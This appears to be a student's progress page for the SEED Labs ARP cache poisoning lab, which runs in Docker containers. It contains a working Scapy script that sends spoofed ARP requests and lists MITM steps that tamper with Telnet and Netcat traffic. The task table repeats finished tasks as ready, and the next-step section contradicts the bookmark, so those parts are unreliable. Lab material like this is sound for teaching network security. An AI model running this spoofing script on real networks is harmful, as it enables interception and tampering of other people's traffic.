# SEED Labs: ARP Cache Poisoning Attack Lab

> **Document Source:** [Web_ARP_Attack.pdf](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/manuals/Web_ARP_Attack.pdf)  
> **Course/Lab Series:** SEED Labs (Prof. Wenliang Du)  
> **Target OS:** SEED Ubuntu 20.04 VM (credentials: `seed` / `dees`)  
> **VM Active Working Directory:** `~/.../Labsetup_APP_Cache` (or `~/Downloads/Labsetup_ARP_Cache/`)  
> **Output Directory:** [Web_ARP_Attack/](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/Web_ARP_Attack/)

---

## 1. Live Lab Status & Active Navigation

> [!IMPORTANT]
> ### [CURRENT BOOKMARK] Task 3: Live MITM on Netcat (Byte-for-Byte Stream Tampering)
> - **Last Verified Step:** Task 2 Step 4 (Live Telnet keystroke modification verified; typed keys replaced on-the-fly with `'Z'`, Server B executed `ZZ`, and Host M logged all tampered packets).
> - **Next Active Step:** Task 3 (Deploy `mitm_nc.py`, connect Netcat on TCP port 9090 between Host A and Host B, and tamper targeted string).
> - **Active Master Guide:** [ARP_Attack_Step_By_Step_Guide.md](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/Web_ARP_Attack/ARP_Attack_Step_By_Step_Guide.md)
> - **Execution Log:** [log.txt](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/Web_ARP_Attack/log.txt)

---

## 2. Verified Live Environment & Topology

| Role | Container Name | Container ID | IP Address | MAC Address | Access Command |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **Host A (Alice)** | `A-10.9.0.5` | `e9bfb83cc26b` | `10.9.0.5` | `02:42:0a:09:00:05` | `docksh e9bfb83cc26b` |
| **Host B (Bob)** | `B-10.9.0.6` | `373738c9e784` | `10.9.0.6` | `02:42:0a:09:00:06` | `docksh 373738c9e784` |
| **Host M (Mallory)** | `M-10.9.0.105` | `5844b50b9f15` | `10.9.0.105` | `02:42:0a:09:00:69` | `docksh 5844b50b9f15` |

- **Subnet:** `10.9.0.0/24`
- **Docker Host Gateway Bridge:** `br-d82a14c4711c` (`10.9.0.1/24`)
- **Shared Code Volume:** `./volumes` on VM is mounted to `/volumes` inside `M-10.9.0.105`.

---

## 3. Tasks Breakdown

| Task | Objective | Key Mechanics | Status |
| :--- | :--- | :--- | :--- |
| **Section 2** | Container Setup & Topology Verification | `dcbuild`, `dcup -d`, `dockps`, `ip address` | [PASSED] Verified |
| **Task 1.A** | ARP Cache Poisoning via Request | Send spoofed ARP Request (`op=1`) to poison Host A's cache. | [PASSED] Verified |
| **Task 1.B** | ARP Cache Poisoning via Reply | Test unsolicited ARP Reply (`op=2`) against existing vs. absent cache entries. | [PASSED] Verified |
| **Task 1.C** | ARP Cache Poisoning via Gratuitous ARP | Test broadcast Gratuitous ARP (`psrc == pdst`) across both cache states. | [PASSED] Verified |
| **Task 2 Step 1** | Continuous Dual Poisoning | Run a 5-second background daemon to lock both Host A and Host B onto Host M's MAC. | [PASSED] Verified |
| **Task 2 Step 2** | Testing with `ip_forward=0` | Verify packet blackholing (100% loss) when Host M refuses to route traffic. | [PASSED] Verified |
| **Task 2 Step 3** | Testing with `ip_forward=1` | Verify transparent forwarding through Host M, evidenced by `ttl=63`. | [PASSED] Verified |
| **Task 2 Step 4** | Live MITM on Telnet | Sniff and substitute live interactive keystrokes (`'s' -> 'Z'`) with BPF loop prevention. | [PASSED] Verified |
| **Task 3** | Live MITM on Netcat | Sniff and replace a targeted string with equal length to maintain TCP sequence alignment. | [CURRENT BOOKMARK] |
| **Task 1.C** | ARP Cache Poisoning via Gratuitous ARP | Test broadcast Gratuitous ARP (`psrc == pdst`) across both cache states. | [READY] |
| **Task 2 Step 1** | Continuous Dual Poisoning | Run a 5-second background daemon to lock both Host A and Host B onto Host M's MAC. | [READY] |
| **Task 2 Step 2** | Testing with `ip_forward=0` | Verify packet blackholing (100% loss) when Host M refuses to route traffic. | [READY] |
| **Task 2 Step 3** | Testing with `ip_forward=1` | Verify transparent forwarding through Host M, evidenced by `ttl=63`. | [READY] |
| **Task 2 Step 4** | Live MITM on Telnet | Sniff and substitute live interactive keystrokes (`'s' -> 'Z'`) with BPF loop prevention. | [READY] |
| **Task 3** | Live MITM on Netcat | Sniff and replace a targeted string with equal length to maintain TCP sequence alignment. | [READY] |

---

## 4. Quick Start: Active Session Reference

From the SEED Ubuntu VM terminal (already inside your active directory `~/.../Labsetup_APP_Cache`):

```bash
# Containers are verified and running:
dockps
# e9bfb83cc26b  A-10.9.0.5
# 373738c9e784  B-10.9.0.6
# 5844b50b9f15  M-10.9.0.105
```

### Next Immediate Action (Task 1.A):
1. **On the VM Host (inside lab folder):**
   ```bash
   cat << 'EOF' > volumes/task1a_request.py
   #!/usr/bin/env python3
   from scapy.all import *

   IP_A = "10.9.0.5"
   MAC_A = "02:42:0a:09:00:05"

   IP_B = "10.9.0.6"
   MAC_M = "02:42:0a:09:00:69"

   ether = Ether(src=MAC_M, dst=MAC_A)
   arp = ARP(
       op=1,
       psrc=IP_B,
       hwsrc=MAC_M,
       pdst=IP_A,
       hwdst="00:00:00:00:00:00"
   )

   pkt = ether / arp
   print("[*] Sending spoofed ARP Request to Host A...")
   sendp(pkt, iface="eth0")
   EOF
   chmod +x volumes/task1a_request.py
   ```
2. **Terminal 1 (Host A):** Check initial cache:
   ```bash
   docksh e9bfb83cc26b
   arp -n
   ```
3. **Terminal 2 (Host M):** Execute attack:
   ```bash
   docksh 5844b50b9f15
   python3 /volumes/task1a_request.py
   ```
4. **Terminal 1 (Host A):** Check poisoned cache:
   ```bash
   arp -n
   # Expected: 10.9.0.6 mapped to 02:42:0a:09:00:69
   ```

---

## 5. Primary Laboratory Guide

For complete, step-by-step instructions, Scapy Python scripts, command flag breakdowns, expected terminal outputs, and theoretical explanations, refer to:

- **[ARP_Attack_Step_By_Step_Guide.md](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/Web_ARP_Attack/ARP_Attack_Step_By_Step_Guide.md)**
